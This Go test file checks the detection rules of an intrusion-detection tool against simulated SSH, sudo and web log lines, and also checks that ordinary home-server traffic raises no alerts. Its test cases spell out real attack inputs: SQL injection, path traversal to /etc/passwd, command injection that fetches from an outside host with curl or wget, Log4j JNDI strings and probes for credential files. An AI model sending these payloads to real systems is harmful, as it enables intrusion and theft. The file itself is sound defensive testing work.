package rules_test

import (
	"bufio"
	"fmt"
	"net/netip"
	"os"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/EForce11/WatchTower/internal/rules"
	"github.com/EForce11/WatchTower/internal/sentry/parse"
	"github.com/EForce11/WatchTower/internal/sentry/proxy"
	"github.com/EForce11/WatchTower/internal/sentry/source"
	synapsev1 "github.com/EForce11/WatchTower/pkg/synapse/v1"
	rulepack "github.com/EForce11/WatchTower/rules"
)

// These tests send lines of logs the whole way: parser, proxy, FieldsOf and the
// rules of the repository.

const (
	attacker = "203.0.113.66"
	home     = "192.0.2.10" // of the family
	browser  = "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"
)

// logged is a line of a log, after a pause.
type logged struct {
	after   time.Duration
	program string // empty: a line of an access log, in which @ is the time
	pid     int
	text    string
}

// sentry is the way of a line through Sentry.
type sentry struct {
	engine  *rules.Engine
	auth    *parse.Auth
	proxies *proxy.Set
	now     time.Time
	n       int
}

func newSentry(tb testing.TB) *sentry {
	tb.Helper()
	e, inactive, err := rules.Compile(rulepack.FS, synapsev1.CollectorTier_COLLECTOR_TIER_C)
	if err != nil || len(inactive) > 0 {
		tb.Fatalf("Compile: %v, inactive %v", err, inactive)
	}
	return &sentry{
		engine: e, auth: parse.NewAuth(),
		proxies: proxy.New([]netip.Prefix{netip.MustParsePrefix("172.18.0.0/16")}, false),
		now:     time.Date(2027, 1, 2, 8, 0, 0, 0, time.UTC),
	}
}

// fields is what the rules see of a line, or nil if it is no event.
func (s *sentry) fields(l logged) (rules.Fields, time.Time) {
	r := &source.Record{Time: s.now, Program: l.program, PID: l.pid, Text: l.text, Source: "test", Trust: source.TrustSystem}
	if l.program != "" {
		ev := s.auth.Parse(r)
		if ev == nil {
			return nil, time.Time{}
		}
		return rules.FieldsOf(ev, "", ""), ev.Time.AsTime()
	}
	r.Text = strings.Replace(l.text, "@", s.now.Format("[02/Jan/2006:15:04:05 -0700]"), 1)
	q := parse.Access(r)
	if q == nil {
		return nil, time.Time{}
	}
	s.proxies.Resolve(q.Event, q.ForwardedFor)
	return rules.FieldsOf(q.Event, q.Path, q.Query), q.Event.Time.AsTime()
}

// read returns what the lines lead to, each title once.
func (s *sentry) read(tb testing.TB, lines []logged) []string {
	tb.Helper()
	var found []string
	for _, l := range lines {
		s.now = s.now.Add(l.after)
		f, at := s.fields(l)
		if f == nil {
			if l.program == "" {
				tb.Errorf("not read: %q", l.text)
			}
			continue
		}
		s.n++
		findings := s.engine.Eval(s.now, at, fmt.Sprintf("00000000-0000-7000-8000-%012x", s.n), f)
		for i := range findings {
			if t := strings.ToLower(strings.TrimPrefix(findings[i].Level.String(), "SEVERITY_")) + ": " + findings[i].Title; !slices.Contains(found, t) {
				found = append(found, t)
			}
		}
	}
	slices.Sort(found)
	return found
}

// web is a line in the combined format.
func web(after time.Duration, ip, method, target string, status int, agent string) logged {
	return logged{after: after, text: fmt.Sprintf(`%s - - @ %q %d 512 "-" %q`, ip, method+" "+target+" HTTP/1.1", status, agent)}
}

func get(target string, status int) []logged {
	return []logged{web(time.Second, attacker, "GET", target, status, "curl/8.5.0")}
}

// many makes lines of a pattern with one %d.
func many(n int, every time.Duration, ip, method, pattern string, status int) []logged {
	out := make([]logged, 0, n)
	for i := range n {
		out = append(out, web(every, ip, method, fmt.Sprintf(pattern, i), status, browser))
	}
	return out
}

// wrong is n connections with a wrong password each.
func wrong(n int, every time.Duration, user string) []logged {
	out := make([]logged, 0, 2*n)
	for i := range n {
		out = append(out,
			logged{every, "sshd-session", 1000 + i, fmt.Sprintf("Failed password for %s from %s port %d ssh2", user, attacker, 40000+i)},
			logged{0, "sshd-session", 1000 + i, fmt.Sprintf("Connection closed by authenticating user %s %s port %d [preauth]", user, attacker, 40000+i)})
	}
	return out
}

func sudo(after time.Duration, pid int, text string) logged { return logged{after, "sudo", pid, text} }

const pam = "pam_unix(sudo:auth): authentication failure; logname=alice uid=1000 euid=0 tty=/dev/pts/0 ruser=alice rhost=  user=alice"

func TestPackFindsAttacks(t *testing.T) {
	const (
		brute     = "medium: SSH brute force"
		slow      = "medium: SSH slow brute force"
		enum      = "medium: SSH user enumeration"
		login     = "high: SSH login after failures"
		sudoThree = "medium: Repeated wrong passwords for sudo"
		sudoRuns  = "medium: Repeated failed runs of sudo"
		scan      = "medium: Web path scan"
		traversal = "medium: Path traversal"
		file      = "high: Path traversal with a successful answer"
		sqli      = "medium: SQL injection"
		command   = "medium: Command injection"
		hole      = "low: Request for a known hole"
	)
	users := make([]logged, 0, 5)
	for i, u := range []string{"admin", "oracle", "test", "pi", "ubuntu"} {
		users = append(users, logged{50 * time.Second, "sshd", 300 + i, fmt.Sprintf("Invalid user %s from %s port %d", u, attacker, 5000+i)})
	}
	words := []string{"admin", "backup", ".git/config", ".env", "wp-login.php", "phpinfo.php", "old", "test", "cgi-bin/", "config.php.bak",
		"db.sql", "server-status", "manager/html", "console", "api/v1", "login", "dump.zip", "shell.php", ".svn/entries", "private"}
	gobuster := make([]logged, 0, len(words))
	proxied := make([]logged, 0, len(words))
	for _, w := range words {
		gobuster = append(gobuster, web(100*time.Millisecond, attacker, "GET", "/"+w, 404, "gobuster/3.6"))
		proxied = append(proxied, logged{after: time.Second, text: `172.18.0.2 - - @ "GET /` + w + ` HTTP/1.1" 404 1 "-" "x" "` + attacker + `"`})
	}
	accepted := logged{time.Second, "sshd-session", 2000, "Accepted password for root from " + attacker + " port 50000 ssh2"}

	for name, tc := range map[string]struct {
		lines []logged
		want  []string
	}{
		"hydra":                             {wrong(5, 2*time.Second, "root"), []string{brute}},
		"hydra, one connection":             {repeat(5, logged{time.Second, "sshd", 9, "Failed password for root from " + attacker + " port 4000 ssh2"}), []string{brute}},
		"slow brute force":                  {wrong(20, 170*time.Second, "root"), []string{slow}},
		"user names":                        {users, []string{enum}},
		"login after guessing":              {append(wrong(5, 20*time.Second, "root"), accepted), []string{login}},
		"login after guessing fast":         {append(wrong(6, time.Second, "root"), accepted), []string{login, brute}},
		"sudo, summary only":                {[]logged{sudo(0, 1, "   alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh"), sudo(time.Minute, 2, "   alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh")}, []string{sudoThree}},
		"sudo, as Debian logs it":           {[]logged{sudo(0, 1, pam), sudo(3*time.Minute, 2, pam), sudo(3*time.Minute, 3, pam)}, []string{sudoRuns}},
		"gobuster":                          {gobuster, []string{hole, scan}},
		"gobuster through a proxy":          {proxied, []string{hole, scan}},
		"traversal, as sent by curl":        {get("/../../../../etc/passwd", 400), []string{traversal}},
		"traversal, encoded":                {get("/static/%2e%2e%2f%2e%2e%2fetc%2fpasswd", 404), []string{traversal}},
		"traversal, encoded twice":          {get("/static/..%252f..%252fetc/passwd", 404), []string{traversal}},
		"traversal, backslash":              {get("/a/..%5c..%5cwindows/win.ini", 404), []string{traversal}},
		"traversal in Java servers":         {get("/app/..;/manager/html", 404), []string{traversal}},
		"traversal behind an alias":         {get("/static../.git/config", 404), []string{hole, traversal}},
		"traversal that works":              {get("/cgi-bin/.%2e/.%2e/.%2e/etc/passwd", 200), []string{file}},
		"traversal in the query":            {get("/view?page=../../../../etc/passwd%00", 200), []string{file}},
		"absolute file in the query":        {get("/view?page=/etc/passwd", 302), []string{traversal}},
		"file URL":                          {get("/fetch?url=file:///etc/passwd", 206), []string{file}},
		"union":                             {get("/p?id=-1%20UNION%20ALL%20SELECT%20NULL,NULL,CONCAT(0x71)--%20-", 200), []string{sqli}},
		"union with comments":               {get("/p?id=1/**/uNiOn/**/SeLeCt/**/password/**/from/**/users", 200), []string{sqli}},
		"union with version comments":       {get("/p?id=1/*!50000union*//*!50000select*/1,2", 200), []string{sqli}},
		"union with line breaks":            {get("/p?id=1%0aunion%0d%0aselect%0b1", 200), []string{sqli}},
		"sqlmap, boolean":                   {get("/p?id=1%29%20AND%205821%3D5821%20AND%20%284423%3D4423", 200), []string{sqli}},
		"sqlmap, time":                      {get("/p?id=1%20AND%20%28SELECT%204211%20FROM%20%28SELECT%28SLEEP%285%29%29%29abcd%29", 200), []string{sqli}},
		"sqlmap, string":                    {get("/p?q=1%25%27%20AND%205821%3D5821%20AND%20%27Ab%25%27%3D%27Ab", 200), []string{sqli}},
		"or without a comparison":           {get("/login?user=x%27%20or%201--%20-&p=1", 200), []string{sqli}},
		"double quotes":                     {get("/login?user=%22%20or%20%22%22%3D%22", 200), []string{sqli}},
		"no spaces at all":                  {get("/p?id=1%27or%271%27=%271", 200), []string{sqli}},
		"operators of MySQL":                {get("/p?id=1%7C%7C1%3D1", 200), []string{sqli}},
		"delay of MSSQL":                    {get("/p?id=1;WAITFOR/**/DELAY%20%270:0:5%27--", 200), []string{sqli}},
		"delay of PostgreSQL":               {get("/p?id=1;select%20pg_sleep(5)--", 200), []string{sqli}},
		"delay in a string":                 {get("/p?id=%27%2Bsleep(5)%2B%27", 200), []string{sqli}},
		"benchmark":                         {get("/p?id=BENCHMARK(5000000,MD5(1))", 200), []string{sqli}},
		"command, delay":                    {get("/p?h=a%3Bsleep%205%3B", 200), []string{command}},
		"command, pipe at the start":        {get("/p?h=%7Cid", 200), []string{command}},
		"command, pipe behind a name":       {get("/p?h=example.org%7Cwhoami", 200), []string{command}},
		"command, and":                      {get("/p?h=a%26%26ping%20-c%203%20198.51.100.9", 200), []string{command}},
		"command, background":               {get("/p?h=a%26curl%20198.51.100.9%2Fx", 200), []string{command}},
		"command, redirection":              {get("/p?h=a%3Bcat%3C/etc/hosts", 200), []string{command}},
		"login bypass":                      {get("/login?user=admin%27--&password=x", 302), []string{sqli}},
		"tautology":                         {get("/login?user=admin%27%20OR%20%271%27=%271", 200), []string{sqli}},
		"command, semicolon":                {get("/ping?host=127.0.0.1;whoami", 200), []string{command}},
		"command, subshell":                 {get("/exec?cmd=$(whoami)", 200), []string{command}},
		"command, encoded":                  {get("/ping?host=127.0.0.1%3B%20cat%20/var/log/syslog", 200), []string{command}},
		"command, line break":               {get("/ping?host=127.0.0.1%0aid", 200), []string{command}},
		"command, no spaces":                {get("/ping?host=127.0.0.1%7Ccat$%7BIFS%7D/var/log/syslog", 200), []string{command}},
		"command, download":                 {get("/cgi-bin/luci/;stok=/locale?form=country&country=$(wget%20http://198.51.100.9/x)", 200), []string{command}},
		"command behind a slash and a path": {get("/x?a=`/usr/bin/id`", 200), []string{command}},

		"or behind a digit":                  {get("/p?id=1or%201=1", 200), []string{sqli}},
		"or behind a comment":                {get("/p?id=1/**/or/**/1=1", 200), []string{sqli}},
		"or behind a bracket":                {get("/p?id=1)or(1=1", 200), []string{sqli}},
		"commix":                             {get("/p?h=127.0.0.1%3Becho%20IOVLRN%24%28%2835%2B57%29%29%24%28echo%20IOVLRN%29IOVLRN", 200), []string{command}},
		"commix, pipe":                       {get("/p?h=127.0.0.1%7Cecho%20IOVLRN%24%28%2835%2B57%29%29%24%28echo%20IOVLRN%29IOVLRN", 200), []string{command}},
		"commix, line break":                 {get("/p?h=127.0.0.1%0Aecho%20IOVLRN%24%28%2835%2B57%29%29%24%28echo%20IOVLRN%29IOVLRN", 200), []string{command}},
		"commix, time":                       {get("/p?h=127.0.0.1%3Bstr%3D%24%28echo%20IOVLRN%29%3Bstr1%3D%24%7B%23str%7D%3Bif%20%5B%20%226%22%20-ne%20%24%7Bstr1%7D%20%5D%3Bthen%20sleep%200%3Belse%20sleep%201%3Bfi", 200), []string{command}},
		"command, output to a file":          {get("/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id%3E/tmp/x)", 200), []string{command}},
		"sql_query on another page":          {get("/p?id=1%27%20union%20select%201,2--%20-&sql_query=", 200), []string{sqli}},
		"sql_query behind a #":               {get("/p?id=1%20or%201=1%23sql_query=", 200), []string{sqli}},
		"a search that is a file of PHP":     {get("/p.php/search?f=../../../../etc/passwd&q=", 200), []string{file}},
		"a search, another parameter":        {get("/search?f=../../../../etc/passwd&faq=", 200), []string{file}},
		"a command in a search of PHP":       {get("/p.php/search?h=;cat%20/etc/passwd&q=", 404), []string{command, traversal}},
		"a command, another parameter":       {get("/search?h=;cat%20/etc/hosts&faq=", 200), []string{command}},
		"explore without a search":           {get("/explore?file=/etc/passwd", 200), []string{file}},
		"below explore":                      {get("/explore/x?file=/etc/passwd&panes=", 200), []string{file}},
		"loki without a search":              {get("/loki/api/v1/labels?file=/etc/passwd", 200), []string{file}},
		"grafana without a search":           {get("/api/ds/query?file=/etc/passwd", 200), []string{file}},
		"a search of nextcloud without text": {get("/ocs/v2.php/search/providers/files/search?file=/etc/passwd", 200), []string{file}},
		"term on another page":               {get("/view?term=/etc/passwd", 200), []string{file}},
		"logs behind a file of PHP":          {get("/p.php/loki/api/v1/x?f=/etc/passwd&query=", 200), []string{file}},
		"explore behind a file of PHP":       {get("/p.php/explore?f=/etc/passwd&left=", 200), []string{file}},
		"grafana behind a file of PHP":       {get("/p.php/api/ds/query?ds_type=&f=/etc/passwd", 200), []string{file}},
		"up from a repository":               {get("/api/v1/repos/alice/image/contents/../../../etc/passwd", 200), []string{file}},
		"up from an editor":                  {get("/alice/image/_edit/../../etc/passwd", 200), []string{file}},
		"up from a new file":                 {get("/alice/image/_new/../../etc/passwd", 200), []string{file}},
		"up from media":                      {get("/media/../../etc/passwd", 200), []string{file}},
		"media with a file in the query":     {get("/media/show?f=/etc/passwd", 200), []string{file}},
		"contents with a file in the query":  {get("/contents/show?f=/etc/passwd", 200), []string{file}},

		"scan with PUT":                   {many(20, time.Second, attacker, "PUT", "/a%d", 404), []string{scan}},
		"scan with DELETE":                {many(20, time.Second, attacker, "DELETE", "/a%d", 404), []string{scan}},
		"scan with TRACE":                 {many(20, time.Second, attacker, "TRACE", "/a%d", 404), []string{scan}},
		"scan with an invented method":    {many(20, time.Second, attacker, "x", "/a%d", 404), []string{scan}},
		"scan with HEAD":                  {many(20, time.Second, attacker, "HEAD", "/a%d", 404), []string{scan}},
		"scan below dav":                  {many(20, time.Second, attacker, "GET", "/remote.php/dav/a%d", 404), []string{scan}},
		"scan with no name before .png":   {many(20, time.Second, attacker, "GET", "/a%d/.png", 404), []string{scan}},
		"scan with no name before .mp4":   {many(20, time.Second, attacker, "GET", "/a%d/.mp4", 404), []string{scan}},
		"scan near covers":                {many(20, time.Second, attacker, "GET", "/cover/%d", 404), []string{scan}},
		"scan near thumbnails":            {many(20, time.Second, attacker, "GET", "/thumb/%d", 404), []string{scan}},
		"scan near people":                {many(20, time.Second, attacker, "GET", "/api/people/%d", 404), []string{scan}},
		"scan near avatars":               {many(20, time.Second, attacker, "GET", "/avatars%d", 404), []string{scan}},
		"scan near chapters":              {many(20, time.Second, attacker, "GET", "/images/%d", 404), []string{scan}},
		"scan for archives":               {many(20, time.Second, attacker, "GET", "/backup%d.tar.zst", 404), []string{scan}},
		"a crawler after the blog moved":  {many(20, time.Second, home, "GET", "/2024/05/post-%d/", 404), []string{scan}},
		"a page with pictures of another": {many(20, 20*time.Millisecond, home, "GET", "/r%d", 404), []string{scan}},

		"hole, settings":             {get("/.env", 404), []string{hole}},
		"hole, settings of an app":   {get("/laravel/.env", 200), []string{hole}},
		"hole, repository":           {get("/.git/config", 200), []string{hole}},
		"hole, head of a repository": {get("/.git/HEAD", 403), []string{hole}},
		"hole, cloud":                {get("/.aws/credentials", 404), []string{hole}},
		"hole, phpunit":              {get("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", 404), []string{hole}},
		"hole, boa":                  {get("/boaform/admin/formLogin?username=ec8&psd=ec8", 404), []string{hole}},
		"hole, HNAP":                 {get("/HNAP1/", 404), []string{hole}},
		"hole, wordpress":            {get("/wp-config.php.bak", 404), []string{hole}},
		"hole, key":                  {get("/.ssh/id_rsa", 404), []string{hole}},
		"hole, thinkphp":             {get("/index.php?s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars[0]=md5", 200), []string{hole}},
		"hole, log4j in the query":   {get("/?x=$%7Bjndi:ldap://198.51.100.9/a%7D", 200), []string{hole}},
		"hole, log4j in the path":    {get("/$%7Bjndi:ldap://198.51.100.9/a%7D", 404), []string{hole}},
		"hole, log4j in the agent":   {[]logged{web(0, attacker, "GET", "/", 200, "${jndi:ldap://198.51.100.9/a}")}, []string{hole}},
		"hole, log4j in a search":    {get("/search?x=$%7Bjndi:ldap://198.51.100.9/a%7D&faq=", 200), []string{hole}},
		"hole, PHP as CGI":           {get("/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", 200), []string{hole}},
		"hole, PHP input":            {get("/v?f=php://input", 200), []string{hole}},
		"hole, PHP filter":           {get("/v?f=php://filter/convert.base64-encode/resource=index", 200), []string{hole}},
	} {
		t.Run(name, func(t *testing.T) {
			if got := newSentry(t).read(t, tc.lines); !slices.Equal(got, tc.want) {
				t.Errorf("got %q, want %q", got, tc.want)
			}
		})
	}
}

func repeat(n int, l logged) []logged { return slices.Repeat([]logged{l}, n) }

// An ordinary day of a family and its administrator gives no finding at all.
func TestPackIsSilentOnAnOrdinaryDay(t *testing.T) {
	one := func(method, target string, status int) []logged {
		return []logged{web(time.Second, home, method, target, status, browser)}
	}
	keys := make([]logged, 0, 12)
	for i := range 2 {
		for range 5 {
			keys = append(keys, logged{time.Second, "sshd", 70 + i, "Failed publickey for alice from " + home + " port 5100 ssh2: ED25519 SHA256:AbCd"})
		}
	}
	keys = append(keys, logged{time.Second, "sshd", 72, "Accepted password for alice from " + home + " port 5200 ssh2"})
	forgot := wrong(4, 5*time.Second, "alice")
	tunnel := append(wrong(8, 30*time.Second, "root"), logged{time.Second, "sshd", 99, "Accepted publickey for alice from " + attacker + " port 50000 ssh2: ED25519 SHA256:AbCd"})

	day := map[string][]logged{
		"two typos, then a login":                                    append(wrong(2, 5*time.Second, "alice"), logged{5 * time.Second, "sshd-session", 50, "Accepted password for alice from " + attacker + " port 50000 ssh2"}),
		"four typos, then a login":                                   append(forgot, logged{5 * time.Second, "sshd-session", 50, "Accepted password for alice from " + attacker + " port 50000 ssh2"}),
		"a login by key behind a tunnel, where all have one address": tunnel,
		"an agent with many keys":                                    keys,
		"ssh port check":                                             repeat(500, logged{5 * time.Second, "sshd", 0, "Connection closed by 192.0.2.3 port 5003 [preauth]"}),
		"one forgotten sudo password": {sudo(0, 1, pam), sudo(time.Second, 1, "   alice : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls"), sudo(5*time.Second, 2, pam),
			sudo(time.Second, 2, "   alice : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/ls")},

		"monitoring":                   many(500, 5*time.Second, home, "GET", "/healthz?n=%d", 200),
		"monitoring of a missing page": repeat(500, web(5*time.Second, home, "GET", "/status", 404, "Uptime-Kuma/1.23")),
		"ten missing icons":            many(10, 50*time.Millisecond, home, "GET", "/apple-touch-icon-%d", 404),
		"a gallery without files":      many(60, 50*time.Millisecond, home, "GET", "/gallery/IMG_%d.JPG", 404),
		"old assets after an update":   many(40, 50*time.Millisecond, home, "GET", "/frontend_latest/chunk.%d.js", 404),
		"map without tiles":            many(80, 50*time.Millisecond, home, "GET", "/tiles/12/2200/%d.png", 404),
		"nextcloud sync":               append(many(200, 50*time.Millisecond, home, "PROPFIND", "/remote.php/dav/files/alice/Photos/%d/", 207), many(40, 50*time.Millisecond, home, "PROPFIND", "/remote.php/dav/files/alice/Neu/%d.pdf", 404)...),
		"nextcloud thumbnails":         many(40, 50*time.Millisecond, home, "GET", "/index.php/apps/files/api/v1/thumbnail/256/256/Documents/%d.pdf", 404),
		"finder on a share":            many(60, 50*time.Millisecond, home, "PROPFIND", "/dav/._photo%d.jpg", 404),
		"immich while it works":        many(60, 50*time.Millisecond, home, "GET", "/api/assets/5d1f0c1e-0000-4000-8000-0000000000%02d/thumbnail?size=preview", 404),
		"jellyfin without covers":      many(60, 50*time.Millisecond, home, "GET", "/Items/%d/Images/Primary?fillHeight=300", 404),
		"docker push":                  many(40, 50*time.Millisecond, home, "HEAD", "/v2/alice/app/blobs/sha256:%064d", 404),
		"maven against gitea":          many(60, 50*time.Millisecond, home, "GET", "/api/packages/alice/maven/org/example/lib%d/1.0/lib.pom", 404),
		"go through a proxy":           many(60, 50*time.Millisecond, home, "GET", "/github.com/example/m%d/@v/list", 404),
		"nextcloud on a phone":         many(40, 100*time.Millisecond, home, "HEAD", "/remote.php/dav/files/alice/InstantUpload/VID_%d.raw", 404),
		"upload to a folder that went": many(40, 100*time.Millisecond, home, "PUT", "/remote.php/dav/files/alice/Gone/%d.pdf", 404),
		"contacts deleted twice":       many(40, 100*time.Millisecond, home, "DELETE", "/remote.php/dav/addressbooks/users/alice/contacts/%d.vcf", 404),
		"preflights of a browser":      many(40, 100*time.Millisecond, home, "OPTIONS", "/api/x%d", 404),
		"immich people":                many(40, 100*time.Millisecond, home, "GET", "/api/people/5d1f0c1e-0000-4000-8000-0000000000%02d/thumbnail?updatedAt=1", 404),
		"paperless without previews":   many(40, 100*time.Millisecond, home, "GET", "/api/documents/%d/thumb/", 404),
		"audiobookshelf":               many(40, 100*time.Millisecond, home, "GET", "/api/items/li_%d/cover", 404),
		"jellyfin chapters":            many(40, 100*time.Millisecond, home, "GET", "/Items/%d/Images/Chapter/0", 404),
		"gitea without avatars":        many(40, 100*time.Millisecond, home, "GET", "/avatars/%032d?size=48", 404),
		"nix cache":                    many(40, 100*time.Millisecond, home, "GET", "/%032d.narinfo", 404),
		"pacman mirror":                many(40, 100*time.Millisecond, home, "GET", "/extra/os/x86_64/lib%d-1.0-1-x86_64.pkg.tar.zst", 404),
		"a gallery without videos":     append(many(20, 100*time.Millisecond, home, "GET", "/gallery/VID_%d.mp4", 404), many(20, 100*time.Millisecond, home, "GET", "/gallery/IMG_%d.MOV", 404)...),
		"apt with an old index":        many(60, 50*time.Millisecond, home, "GET", "/debian/pool/main/l/lib%d_1.0-1_amd64.deb", 404),
	}
	// Single requests, from both sides of the line.
	for i, target := range []string{
		"/wp-login.php", "/index.php?a=1;b=2", "/index.php?a=1;id=5&ls=2", "/search?q=union+of+select+committees", "/c%23--intro", "/a#b",
		"/search?q=western+union+select+branch", "/search?q=students+union+select+a+new+board", "/search?q=credit+union+-+select+a+branch",
		"/search?q=sleep+and+dreams+or+nightmares", "/search?q=sleep(3)", "/search?q=O%27Reilly+and+sons", "/search?q=rock+%27n%27+roll+or+jazz",
		"/search?q=dog|cat", "/search?q=dogs;+cats+and+more", "/shopping?add=milk%0acat+food%0abread", "/search?q=find+a+job;+sleep+well",
		"/api/v1/query?query=up+%3D%3D+1+and+on(instance)+rate(http_requests_total%5B5m%5D)+%3E+0+or+vector(0)",
		"/api/datasources/proxy/1/query?db=telegraf&q=SELECT+mean(%22usage_idle%22)+FROM+%22cpu%22+WHERE+(%22host%22+%3D~+/%5Enas%24/+AND+%22cpu%22+%3D+%27cpu-total%27)+AND+time+%3E%3D+now()+-+6h+GROUP+BY+time(30s)",
		"/loki/api/v1/query_range?query=%7Bjob%3D%22sshd%22%7D+%7C%3D+%22Failed%22+%7C+json+%7C+line_format+%22%7B%7B.msg%7D%7D%22",
		"/d/abc/nodes?var-host=(nas%7Cpi%7Ccat)&from=now-6h&to=now&orgId=1",
		"/phpmyadmin/index.php?route=/sql&db=shop&table=orders&sql_query=SELECT+id+FROM+a+UNION+SELECT+1+FROM+b+WHERE+x%3D1+OR+1%3D1&pos=0",
		"/Items?SortBy=SortName&Fields=PrimaryImageAspectRatio,MediaSources&userId=5d1f", "/Items?fields=name|id|genres",
		"/w/api.php?action=query&prop=revisions&rvprop=ids|timestamp|user|content",
		"/api/states", "/api/history/period/2027-01-01T00:00:00+00:00?filter_entity_id=sensor.sleep_time&minimal_response",
		"/api/assets/5d1f/thumbnail?size=thumbnail&c=%2BvcJ", "/ocs/v2.php/search/providers/files/search?term=tax+2026+and+2027",
		"/alice/notes/src/branch/main/docs/etc/passwd.md", "/alice/image/src/branch/main/rootfs/etc/passwd", "/alice/notes/raw/branch/main/etc/passwd",
		"/alice/app/search?q=%22../../utils%22&t=", "/explore/code?q=open(%22/etc/passwd%22)", "/explore/code?q=time.sleep(5)", "/explore/code?q=curl+x+|+bash",
		"/music/Greatest%20Hits.../01.mp3", "/files?name=to+be+continued...", "/remote.php/dav/files/alice/backup/etc/passwd",
		"/notes?text=buy+2+or+3+--+maybe+4&x=1", "/notes?text=2+or+3+%23eggs", "/notes?text=html+%26+php+8.3+or+later", "/notes?text=wash+%26+curl+hair",
		"/search?q=%22sleep(5)%22", "/search?q=%22union+select%22", "/notes?title=ping+john;+cat+to+the+vet", "/login?next=dashboard&&lang=en", "/api/x?filter=(a+eq+1)+and+(b+eq+2)",
		// Sensors and lights that report with GET.
		"/update?sensor1=21.5&sensor2=40", "/api/report?indoor1=20&outdoor1=5", "/set?color1=255&color2=0", "/d/abc/house?var-floor1=2&var-sensor1=20",
		"/x?author1=3", "/x?brand1=7", "/x?my_sensor1=3",
		// The administrator looks for attacks in the logs.
		"/explore?schemaVersion=1&panes=%7B%22a%22:%7B%22queries%22:%5B%7B%22expr%22:%22%7Bjob%3D%5C%22nginx%5C%22%7D%20%7C%3D%20%5C%22/etc/passwd%5C%22%22%7D%5D%7D%7D",
		"/grafana/explore?orgId=1&left=%7B%22queries%22:%5B%7B%22expr%22:%22%7Bjob%3D%5C%22nginx%5C%22%7D%20%7C%3D%20%5C%22../../%5C%22%22%7D%5D%7D",
		"/explore?schemaVersion=1&panes=%7B%22a%22:%7B%22expr%22:%22%7Bjob%3D%5C%22nginx%5C%22%7D%20%7C%3D%20%60$%7Bjndi:%60%22%7D%7D",
		"/loki/api/v1/query_range?query=%7Bjob%3D%22nginx%22%7D+%7C%3D+%22/etc/passwd%22", "/loki/api/v1/query_range?limit=9&query=%7Bjob%3D%22nginx%22%7D+%7C%3D+%22../../%22",
		"/loki/api/v1/query_range?query=%7Bjob%3D%22nginx%22%7D+%7C%3D+%22php://input%22",
		"/api/ds/query?ds_type=loki&query=%7Bjob%3D%22nginx%22%7D+%7C%3D+%22/etc/passwd%22", "/api/ds/query?ds_type=loki&query=%7Bjob%3D%22nginx%22%7D+%7C%3D+%22auto_prepend_file%22",
		"/ocs/v2.php/search/providers/files/search?term=/etc/passwd", "/ocs/v2.php/search/providers/files/search?cursor=1&term=../../x",
		"/ocs/v2.php/search/providers/files/search?term=php://input",
		"/alice/image/_edit/main/rootfs/etc/passwd", "/alice/image/_new/main/rootfs/etc/passwd", "/alice/image/media/branch/main/etc/passwd",
		"/api/v1/repos/alice/image/media/etc/passwd", "/api/v1/repos/alice/image/contents/etc/passwd", "/login?next=../index.php",
		"/pma/index.php?route=/sql&sql_query=SELECT+1+UNION+SELECT+1", "/phpMyAdmin/sql.php?sql_query=SELECT+1+UNION+SELECT+1",
		// What only looks like the output of a command.
		"/shopping?add=milk%0aEcho+Dot%0abread", "/notes?text=get+up+at+6;+sleep+8+hours", "/notes?text=first+eat;+then+sleep+well", "/notes?text=cheap;+echo+of+the+past",
		// Files of these names that somebody keeps, and searches for what scanners send.
		"/alice/app/src/branch/main/.env", "/alice/app/_edit/main/.env", "/remote.php/dav/files/alice/docker/.env", "/files/docker/.env", "/api/resources/docker/.env",
		"/remote.php/dav/files/alice/src/app/.git/config", "/remote.php/dav/files/alice/src/app/.git/HEAD", "/remote.php/dav/files/alice/backup/.ssh/id_ed25519",
		"/alice/shop/src/branch/main/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/alice/app.git/HEAD", "/alice/app.git/config", "/docs/.env.example", "/wp-config.php",
		"/explore/code?q=php://input", "/explore/code?type=&q=auto_prepend_file", "/search?q=$%7Bjndi:", "/search?q=think+invokefunction", "/search?q=i+think+so",
		"/cgi-bin/luci/;stok=/login?form=auth", "/cgi-bin/luci/;stok=5d1f0c1e/admin/status", "/instances/5d1f/actuator/env",
		"/pool/main/b/bash/bash_5.2.deb", "/simple/requests/", "/?utm_source=a&b=c&cat=5&id=7&sh=1",
	} {
		day[fmt.Sprintf("request %d %.40s", i, target)] = one("GET", target, 200)
	}
	for name, lines := range day {
		t.Run(name, func(t *testing.T) {
			if got := newSentry(t).read(t, lines); len(got) > 0 {
				t.Errorf("found %q", got)
			}
		})
	}
}

// The log of the virtual machine of internal/sentry/parse: many wrong passwords
// within minutes, and nothing to find when the same lines are spread over days.
func TestPackOnARecordedLog(t *testing.T) {
	for _, tc := range []struct {
		every time.Duration
		want  bool
	}{{time.Second, true}, {time.Hour, false}} {
		f, err := os.Open("../sentry/parse/testdata/vm/sshd-journal.txt")
		if err != nil {
			t.Fatal(err)
		}
		var lines []logged
		for s := bufio.NewScanner(f); s.Scan(); {
			l := logged{after: tc.every}
			head, text, ok := strings.Cut(s.Text(), "]: ")
			program, pid, ok2 := strings.Cut(head, "[")
			if _, err := fmt.Sscan(pid, &l.pid); err != nil || !ok || !ok2 {
				continue
			}
			l.program, l.text = program, text
			lines = append(lines, l)
		}
		_ = f.Close()
		got := newSentry(t).read(t, lines)
		if slices.Contains(got, "medium: SSH brute force") != tc.want || !tc.want && len(got) > 0 {
			t.Errorf("every %s: found %q in %d lines", tc.every, got, len(lines))
		}
	}
}

// A request that is longer than a line is cut, so its status and what follows are
// lost. nginx writes one byte as four characters, so 4,200 bytes are enough. The
// rules see only what is left.
func TestPackOnCutRequests(t *testing.T) {
	const sqli = "1%20union%20select%201"
	for name, tc := range map[string]struct {
		query string
		want  []string
	}{
		"text behind the cut":  {"p=" + strings.Repeat(`\xff`, 4200) + "&id=" + sqli, nil},
